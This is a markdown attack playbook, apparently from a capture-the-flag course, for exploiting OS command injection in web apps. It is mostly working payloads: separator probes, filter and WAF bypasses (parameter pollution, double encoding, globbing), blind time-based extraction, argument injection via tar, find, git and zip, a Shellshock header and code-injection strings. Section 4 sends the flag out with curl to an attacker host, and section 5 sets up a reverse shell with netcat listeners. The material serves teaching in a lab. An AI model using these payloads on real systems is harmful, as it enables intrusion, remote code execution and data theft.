# Path: OS command injection

Use when: a field is obviously handed to a system tool (ping/host/IP, nslookup, file/dir name,
backup/tar/zip, convert, "run diagnostic", "exec", log writer). CWE-78/77/88.
Technique notes: [cmdi](../05-injection/cmdi.md) and its family (linked per step).

## 1. Baseline, then the four classic probes
```bash
curl -s $T/ping --data-urlencode 'host=127.0.0.1'                 # baseline: what normal output looks like
for p in '127.0.0.1;id' '127.0.0.1|id' '$(id)' '`id`' $'127.0.0.1\nid' '127.0.0.1&&id'; do
  echo "== $p"; curl -s $T/ping --data-urlencode "host=$p" | grep -E 'uid=|blocked|invalid' ; done
```
(Use `--data-urlencode`: `;` `&` `|` newline must be encoded.)

| You see | Go |
|---|---|
| `uid=` with one of them | §5 read the flag (inj1 `;`, inj5 `;` in a tar arg, inj2 newline) |
| `uid=` nowhere, but normal output | §2 (filter?) |
| 403 / "blocked" / "malicious" | §3 WAF |
| output never shown (just "done"/"queued") | §4 blind |
| error mentions the tool (`ping: unknown host 127.0.0.1;id`) | no shell (argument array) → §6 argument injection |

## 2. Find out what the filter does (don't guess)
```bash
python scripts/injection/charfilter_probe.py "$T/ping" --data 'host=FUZZ'
```
Standard tools: Burp Intruder on `host` with `wordlists/fuzz/special-chars.txt` (sort by status/length),
or `commix -u "$T/ping" --data "host=127.0.0.1" -p host --batch` which tries the separators itself
([filter-bypass](../05-injection/cmdi-filter-bypass.md), [commix](../tools/commix.md)).
It sends `MARK<c>MARK` per char and says **passed / stripped / blocked**.

| Result | Use (detail: [cmdi-filter-bypass](../05-injection/cmdi-filter-bypass.md)) |
|---|---|
| `;` stripped, newline passes | `127.0.0.1%0aid` (inj2) |
| `; \| &` stripped, `$(`/backtick pass | `$(id)`, `` `id` `` |
| all separators gone, `*` `?` pass, only the **argument** is yours | glob: `/fl?g/*`, `/flag/*` (inj8) |
| space blocked | `${IFS}`, `$IFS$9`, `<`, `{cat,/flag/flag}`, `%09` |
| word `flag` blocked | `/fl''ag/fl''ag`, `/f?ag/f?ag`, `$(printf '\146\154\141\147')` octal (inj13) |
| `cat` blocked | `tac`, `head`, `nl`, `c''at`, `/bin/c?t`, `while read l;do echo $l;done</flag/flag` |
| `/` blocked | `${HOME:0:1}` |
| output with `flag{` hidden | `\| base64`, `\| rev`, `\| xxd -p` |

## 3. A WAF answers "blocked" (CWE-184 / encoding)
```bash
python scripts/injection/waf_variants.py $T/run cmd "ls;cat /flag/flag" --clean ls
# curl only, the two classic bypasses:
curl -s "$T/run?cmd=ls&cmd=ls%3b+cat+/flag/flag"      # HPP: WAF reads one copy, app the other
curl -s "$T/run?cmd=ls%253b+cat+/flag/flag"           # double encoding
```
| Works | Means → note |
|---|---|
| `?cmd=ls&cmd=ls;id` (2nd copy) | HTTP parameter pollution: WAF reads the 1st, app the last (inj14) |
| `%253b` (double-encoded `;`) | app decodes again after the WAF (inj14) |
| body instead of query, JSON instead of form | WAF only inspects one place |
| none | char-level: back to §2 on what reaches the app |
Note: [cmdi-waf-evasion](../05-injection/cmdi-waf-evasion.md)

## 4. Command runs but you don't see output
| Test | You see | Go |
|---|---|---|
| `127.0.0.1;sleep 5` vs `;sleep 0` | 5 s difference | it runs → pick an output channel ↓ |
| there's a log / history / report page | your line appears there | `x$(cat /flag/flag)` then read that page (inj7) |
| web root writable | `;cat /flag/flag > /app/static/x.txt` → `GET /static/x.txt` | done |
| egress to you (80/443) | `;curl http://YOU/$(base64 -w0 /flag/flag)` + `python scripts/xss/catch_server.py --port 80` (or `python3 -m http.server 80` / `nc -lvnp 80`) | done |
| nothing else | read char by char: `python scripts/injection/blind_cmd_time.py $T/ping --data 'host=127.0.0.1;{cmd}' --file /flag/flag`, or `commix -u $T/ping --data 'host=127.0.0.1' -p host --batch --technique=t --os-cmd 'cat /flag/flag'` | slow but sure |
Note: [cmdi-blind-oob](../05-injection/cmdi-blind-oob.md)

## 5. Read the flag
```bash
;cat /flag/flag        ;ls -la / /flag       ;env | grep -i flag        ;find / -name '*flag*' 2>/dev/null
```
| You see | Go |
|---|---|
| `flag{` | done |
| `Permission denied` | [privesc-basics](../11-post-exploitation/privesc-basics.md) (`sudo -l`, SUID) |
| not in `/flag` | [find-the-flag](../11-post-exploitation/find-the-flag.md), [04-where-is-the-flag](../00-start/04-where-is-the-flag.md) |
| need a real shell | [reverse-shells](../11-post-exploitation/reverse-shells.md) (`python scripts/web/revshell.py IP 443`, or pick one on revshells.com; listener `nc -lvnp 443`) |

## 6. No shell, but you control an **argument** (CWE-88)
The tool is run as an argv list; your value is one argument.
| Tool | Try |
|---|---|
| `tar` | `--checkpoint=1 --checkpoint-action=exec=id` |
| `find` | `-exec cat /flag/flag ;` |
| `curl`/`wget` | `-o /app/static/x` / `file:///flag/flag`, `-d @/flag/flag http://YOU` |
| `git` | `--upload-pack='id'` |
| `zip` | `-T -TT 'sh -c id'` |
| anything | value starting with `-` changes options → `--help` reveals which tool |
Note: [argument-injection](../05-injection/argument-injection.md)

## 7. The injection isn't where you type it
| Feature | Path |
|---|---|
| you **save** a setting (path, name, hostname), another button runs it ("ship", "run backup") | save `/tmp;id` → trigger → output on the trigger page (inj11) → [cmdi-second-order](../05-injection/cmdi-second-order.md) |
| you **upload** a plugin/script, then "run tool X" | name your upload like a tool the runner calls (`tar`, `ls`) → PATH hijack (inj10) → [cmdi-path-hijack](../05-injection/cmdi-path-hijack.md) |
| "exec into pod" / "deploy function" API | the command goes in `args`/body, the name is allow-listed (inj13) → [cmdi §exec APIs](../05-injection/cmdi.md#exec-apis--function-platforms) |
| `/cgi-bin/*.sh` or `*.cgi`, "legacy / never decommissioned", live output but **no parameter** to inject into | `-H 'User-Agent: () { :;}; echo; /bin/cat /flag/flag'` (also `Referer`, `Cookie`); blind: `/bin/sleep 5` → [shellshock](../05-injection/shellshock.md) (midterm [mt6](../challenges/midterm-2026/mt6-legacy-diagnostics/README.md)) |
| field goes into `eval`/`exec` of Python/PHP/JS (calculator, "expression", filter rule) | `__import__('os').popen('id').read()` / `system('id')` → [code-injection](../05-injection/code-injection.md) |
